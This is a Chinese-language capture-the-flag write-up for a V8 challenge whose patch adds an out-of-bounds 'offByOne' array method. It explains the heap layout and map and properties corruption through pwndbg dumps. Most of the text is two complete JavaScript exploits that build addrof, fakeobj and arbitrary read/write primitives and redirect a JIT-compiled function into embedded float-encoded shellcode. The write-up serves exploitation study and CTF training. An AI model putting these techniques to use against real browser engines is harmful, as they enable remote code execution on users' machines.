       ArraySingleArgumentConstructor)                                          \
   TFC(ArrayNArgumentsConstructor, ArrayNArgumentsConstructor)                  \
   CPP(ArrayConcat)                                                             \
+  CPP(ArrayOffByOne)                                                           \
   /* ES6 #sec-array.prototype.fill */                                          \
   CPP(ArrayPrototypeFill)                                                      \
   /* ES7 #sec-array.prototype.includes */                                      \
diff --git a/src/compiler/typer.cc b/src/compiler/typer.cc
index 9a346d134b9..ce31f92b876 100644
--- a/src/compiler/typer.cc
+++ b/src/compiler/typer.cc
@@ -1937,6 +1937,8 @@ Type Typer::Visitor::JSCallTyper(Type fun, Typer* t) {
       return Type::Receiver();
     case Builtin::kArrayUnshift:
       return t->cache_->kPositiveSafeInteger;
+	case Builtin::kArrayOffByOne:
+	  return Type::Receiver();

     // ArrayBuffer functions.
     case Builtin::kArrayBufferIsView:
diff --git a/src/d8/d8.cc b/src/d8/d8.cc
index facf0d86d79..382c015bc48 100644
--- a/src/d8/d8.cc
+++ b/src/d8/d8.cc
@@ -3364,7 +3364,7 @@ Local<FunctionTemplate> Shell::CreateNodeTemplates(

 Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   Local<ObjectTemplate> global_template = ObjectTemplate::New(isolate);
-  global_template->Set(Symbol::GetToStringTag(isolate),
+/*  global_template->Set(Symbol::GetToStringTag(isolate),
                        String::NewFromUtf8Literal(isolate, "global"));
   global_template->Set(isolate, "version",
                        FunctionTemplate::New(isolate, Version));
@@ -3385,13 +3385,13 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   global_template->Set(isolate, "readline",
                        FunctionTemplate::New(isolate, ReadLine));
   global_template->Set(isolate, "load",
-                       FunctionTemplate::New(isolate, ExecuteFile));
+                       FunctionTemplate::New(isolate, ExecuteFile));*/
   global_template->Set(isolate, "setTimeout",
                        FunctionTemplate::New(isolate, SetTimeout));
   // Some Emscripten-generated code tries to call 'quit', which in turn would
   // call C's exit(). This would lead to memory leaks, because there is no way
   // we can terminate cleanly then, so we need a way to hide 'quit'.
-  if (!options.omit_quit) {
+/*  if (!options.omit_quit) {
     global_template->Set(isolate, "quit", FunctionTemplate::New(isolate, Quit));
   }
   global_template->Set(isolate, "testRunner",
@@ -3410,7 +3410,7 @@ Local<ObjectTemplate> Shell::CreateGlobalTemplate(Isolate* isolate) {
   if (i::v8_flags.expose_async_hooks) {
     global_template->Set(isolate, "async_hooks",
                          Shell::CreateAsyncHookTemplate(isolate));
-  }
+  }*/

   return global_template;
 }
diff --git a/src/init/bootstrapper.cc b/src/init/bootstrapper.cc
index 48249695b7b..99dc014c13c 100644
--- a/src/init/bootstrapper.cc
+++ b/src/init/bootstrapper.cc
@@ -2533,6 +2533,8 @@ void Genesis::InitializeGlobal(Handle<JSGlobalObject> global_object,

     SimpleInstallFunction(isolate_, proto, "at", Builtin::kArrayPrototypeAt, 1,
                           true);
+    SimpleInstallFunction(isolate_, proto, "offByOne",
+                          Builtin::kArrayOffByOne, 1, false);
     SimpleInstallFunction(isolate_, proto, "concat",
                           Builtin::kArrayPrototypeConcat, 1, false);
     SimpleInstallFunction(isolate_, proto, "copyWithin",
```

提供了方法`offByOne`

当传入一个参数时 , 会越界8字节读取

当传入两个参数时, 会越界写入8字节

也就是方法的名字`OffByOne` , 在x64pwn中的`offbyone`可以用来修改`chunk_size`

在v8中 , `OffByOne` 可以覆盖的成员为`map`和`properties`

#### Map

我们说过, map是用来记录一个obj的类型的(是浮点数组还是对象数组?有什么外联属性?)

- 如果我们obj_array的map修改为double_array , 就可以以浮点数形式读取obj的压缩指针
- 这样就可以实现 `GetAddressOf`
- 如果我们将double_array的map修改为obj_array的map , 就可以将浮点数的高/低32位作为压缩指针取出
- 也就是实现了`GetFakeObj`

有了这两个原语, 就变回了`Level 3`

但是这样利用的前提就是array1.element和array2的紧邻的

```js
//jit
var a=[1.2,1.3];
var b=[a,a];
peek(a);
peek(b);
bug();
```

对于这样构造的两个数组

```js
pwndbg> job 0xe0a00119bf9
0xe0a00119bf9: [JSArray]
 - map: 0x0e0a001cb821 <Map[16](PACKED_DOUBLE_ELEMENTS)> [FastProperties]
 - prototype: 0x0e0a001cb179 <JSArray[0]>
 - elements: 0x0e0a00119c11 <FixedDoubleArray[2]> [PACKED_DOUBLE_ELEMENTS]
 - length: 2
 - properties: 0x0e0a00000725 <FixedArray[0]>
 - All own properties (excluding elements): {
    0xe0a00000d99: [String] in ReadOnlySpace: #length: 0x0e0a00025fed <AccessorInfo name= 0x0e0a00000d99 <String[6]: #length>, data= 0x0e0a00000069 <undefined>> (const accessor descriptor, attrs: [W__]), location: descriptor
 }
 - elements: 0x0e0a00119c11 <FixedDoubleArray[2]> {
           0: 1.2
           1: 1.3
 }
pwndbg> x/wx 0x0e0a00119c11-1
0xe0a00119c10:	0x000008a9
pwndbg>
0xe0a00119c14:	0x00000004
pwndbg>
0xe0a00119c18:	0x33333333
pwndbg>
0xe0a00119c1c:	0x3ff33333
pwndbg>
0xe0a00119c20:	0xcccccccd
pwndbg>
0xe0a00119c24:	0x3ff4cccc
pwndbg>
0xe0a00119c28:	0x0000056d
pwndbg>
0xe0a00119c2c:	0x00000004
pwndbg>
0xe0a00119c30:	0x00000000
pwndbg>
0xe0a00119c34:	0x00000000
pwndbg> job 0xe0a00119c28+1
0xe0a00119c29: [FixedArray]
 - map: 0x0e0a0000056d <Map(FIXED_ARRAY_TYPE)>
 - length: 2
         0-1: 0
```

可以发现和a.element紧邻的对象居然是一个幽灵`obj` (如果有知道为什么的师傅可以麻烦告诉我一下吗, 谢谢了otz)

我找到的方法是

```js
//jit
var a=[1.2,1.3];
var b=new Array(a,a);
peek(a);
peek(b);
bug();
```

这样a.element就紧贴着b, 可以修改b的map

```js
pwndbg> job 0x375a00119bf9
0x375a00119bf9: [JSArray]
 - map: 0x375a001cb821 <Map[16](PACKED_DOUBLE_ELEMENTS)> [FastProperties]
 - prototype: 0x375a001cb179 <JSArray[0]>
 - elements: 0x375a00119c11 <FixedDoubleArray[2]> [PACKED_DOUBLE_ELEMENTS]
 - length: 2
 - properties: 0x375a00000725 <FixedArray[0]>
 - All own properties (excluding elements): {
    0x375a00000d99: [String] in ReadOnlySpace: #length: 0x375a00025fed <AccessorInfo name= 0x375a00000d99 <String[6]: #length>, data= 0x375a00000069 <undefined>> (const accessor descriptor, attrs: [W__]), location: descriptor
 }
 - elements: 0x375a00119c11 <FixedDoubleArray[2]> {
           0: 1.2
           1: 1.3
 }
pwndbg> x/wx 0x375a00119c11-1
0x375a00119c10:	0x000008a9
pwndbg>
0x375a00119c14:	0x00000004
pwndbg>
0x375a00119c18:	0x33333333
pwndbg>
0x375a00119c1c:	0x3ff33333
pwndbg>
0x375a00119c20:	0xcccccccd
pwndbg>
0x375a00119c24:	0x3ff4cccc
pwndbg>
0x375a00119c28:	0x001cb8a1
pwndbg> job 0x375a00119c28+1
0x375a00119c29: [JSArray]
 - map: 0x375a001cb8a1 <Map[16](PACKED_ELEMENTS)> [FastProperties]
 - prototype: 0x375a001cb179 <JSArray[0]>
 - elements: 0x375a00119c41 <FixedArray[2]> [PACKED_ELEMENTS]
 - length: 2
 - properties: 0x375a00000725 <FixedArray[0]>
 - All own properties (excluding elements): {
    0x375a00000d99: [String] in ReadOnlySpace: #length: 0x375a00025fed <AccessorInfo name= 0x375a00000d99 <String[6]: #length>, data= 0x375a00000069 <undefined>> (const accessor descriptor, attrs: [W__]), location: descriptor
 }
 - elements: 0x375a00119c41 <FixedArray[2]> {
         0-1: 0x375a00119bf9 <JSArray[2]>
 }
```

`double_array_map`和`obj_array_map`可以直接拿从`gdb`里来用(不太稳定就是了, 不过跑个七八次也能rce)

#### properties

本题的正解是修改外联属性指针

基础原理阅读这里 : <https://v8.dev/blog/elements-kinds>

当obj没有外联属性成员时 , properties为一个固定的压缩指针`0x725`

当拥有了成员后 , properties会来到obj的附近

也就是我们可以通过越界读properties , 加减偏移得到obj的地址

这之后修改properties就可以实现小范围内的任意地址写 , 如果修改a的lenth成员就变回了`Level 4`了

但是这个除了要求`a.element`和`obj`相邻, 而且要求obj拥有一个`smi`的外联属性

#### 堆风水

这里的堆风水就比较简单了, 直接如下创建即可满足相邻的条件

```js
var a = [1.1];
var obj = {in:1};
obj.first=0x100;
```

### EXP1(map)

```js
var f64 = new Float64Array(1);
var u64 = new BigUint64Array(f64.buffer);
var u32 = new Uint32Array(f64.buffer);
function i2f(i){u64[0]=BigInt(i);return f64[0];}
function f2i(i){f64[0]=i;return u64[0];}
function u2f(low,hig){u32[0]=low;u32[1]=hig;return f64[0];}
function u2i(low,hig){u32[0]=low;u32[1]=hig;return u64[0];}
function f2l(i){f64[0]=i;return u32[0];}
function i2l(i){u64[0]=i;return u32[0];}
function f2h(i){f64[0]=i;return u32[1];}
function i2h(i){u64[0]=i;return u32[1];}
//function bug(){%SystemBreak();}
//function peek(obj){%DebugPrint(obj);console.log("\n\n\n------------------------------------------------------------------------\n\n\n");}
function log(msg){console.log(msg.toString(16));console.log("\n------------------------------------------------------------------------\n");}
function Read(obj){return f2i(obj.offByOne());}
function Write(obj,val){obj.offByOne(val);}
function shellcode() {
    return [1.9995716422075807e-246,
    1.9710255944286777e-246,
    1.97118242283721e-246,
    1.971136949489835e-246,
    1.9711826272869888e-246,
    1.9711829003383248e-246,
    -9.254983612527998e+61];
}
for(let i=0;i<1000;i++){shellcode();}
var tmp =[shellcode,shellcode];
var a = [1.5,1.3];
var b = new Array(a,a);
var f_head=0x00000725001cb821;
var o_head=0x00000725001cb8a1;//0x00000725001cb8a1
//Write(a,i2f(head));
function GetAddressOf(obj){b[0]=obj;Write(a,i2f(f_head));let tmp=b[0];Write(a,i2f(o_head));return f2l(tmp);}
function FakeObj(address){Write(a,i2f(f_head));b[0]=u2f(address,address);Write(a,i2f(o_head));return b[1];}
sc =GetAddressOf(shellcode);
var sh = FakeObj(sc);
//Write(a,i2f(f_head));
//b[0]=u2f(sc,sc);
//Write(a,i2f(o_head));
//var sh=b[0];

var c=[i2f(f_head),u2f(0,0x100)];
var c_addr=GetAddressOf(c);
fake=c_addr+0x64;
//var fake_obj=FakeObj(fake);
Write(a,i2f(f_head));
b[0]=u2f(fake,fake);
Write(a,i2f(o_head));
var fake_obj=b[0];
function aar(address){c[1]=u2f(address-8,0x100);return f2i(fake_obj[0]);}
function aaw(address,val){c[1]=u2f(address-8,0x100);fake_obj[0]=i2f(val);}
sc =GetAddressOf(shellcode);
code = i2l(aar(sc+0xc));
rwx = aar(code+0x14);
log(rwx);
aaw(code+0x14,rwx+0x6bn);

//peek(shellcode);
//bug();
shellcode();
```

### EXP2(properties)

```js
var f64 = new Float64Array(1);
var u64 = new BigUint64Array(f64.buffer);
var u32 = new Uint32Array(f64.buffer);
function i2f(i){u64[0]=BigInt(i);return f64[0];}
function f2i(i){f64[0]=i;return u64[0];}
function u2f(low,hig){u32[0]=low;u32[1]=hig;return f64[0];}
function u2i(low,hig){u32[0]=low;u32[1]=hig;return u64[0];}
function f2l(i){f64[0]=i;return u32[0];}
function i2l(i){u64[0]=i;return u32[0];}
function f2h(i){f64[0]=i;return u32[1];}
function i2h(i){u64[0]=i;return u32[1];}
//function bug(){%SystemBreak();}
//function peek(obj){%DebugPrint(obj);console.log("\n\n\n------------------------------------------------------------------------\n\n\n");}
function log(msg){console.log(msg.toString(16));console.log("\n------------------------------------------------------------------------\n");}
//offByOne:method
function Read(obj){return f2i(obj.offByOne());}
function Write(obj,val){obj.offByOne(val);}
function shellcode() {
    return [1.9995716422075807e-246,
    1.9710255944286777e-246,
    1.97118242283721e-246,
    1.971136949489835e-246,
    1.9711826272869888e-246,
    1.9711829003383248e-246,
    -9.254983612527998e+61];
}
for(let i=0;i<0x10000;i++){shellcode();}
//------------------------------------------------------//
var a = [1.1];
var obj = {in:1};
obj.first=0x100;
var c =[1.2];
var head = Read(a);
obj_map = i2l(head);
obj_pro = i2h(head);
a_addr = obj_pro-0x7c;
a_len = a_addr+0xc;
a_ele_len = a_addr+0x1c;
//-------------------------------------------------------//
Write(a,u2f(obj_map,a_ele_len-8));
obj.first=0x100;
Write(a,u2f(obj_map,a_len-8));
obj.first=0x100;
//-------------------------------------------------------//
f_map=f2l(a[0x10]);
f_pro=f2h(a[0x10]);
//--------------------------------------------------------//
var Obj =[a];
Obj_map =f2l(a[0x2a]);
Obj_pro =f2h(a[0x2a]);
//a[0x2a] = u2f(f_map,Obj_pro);
function GetAddressOf(obj){Obj[0]=obj;a[0x2a] = u2f(f_map,Obj_pro);var tmp=Obj[0];a[0x2a] = u2f(Obj_map,Obj_pro);return f2l(tmp);}
function aar(addr){a[0x11]=u2f(addr-8,0x20);return f2i(c[0]);}
function aaw(addr,val){a[0x11]=u2f(addr-8,0x20);c[0]=i2f(val);}
sc = GetAddressOf(shellcode);
code = i2l(aar(sc+0xc));
rwx = aar(code+0x14);
aaw(code+0x14,rwx+0x6bn);
//bug();
shellcode();
```

---

先更这么多 , 会尽快更新完的

---
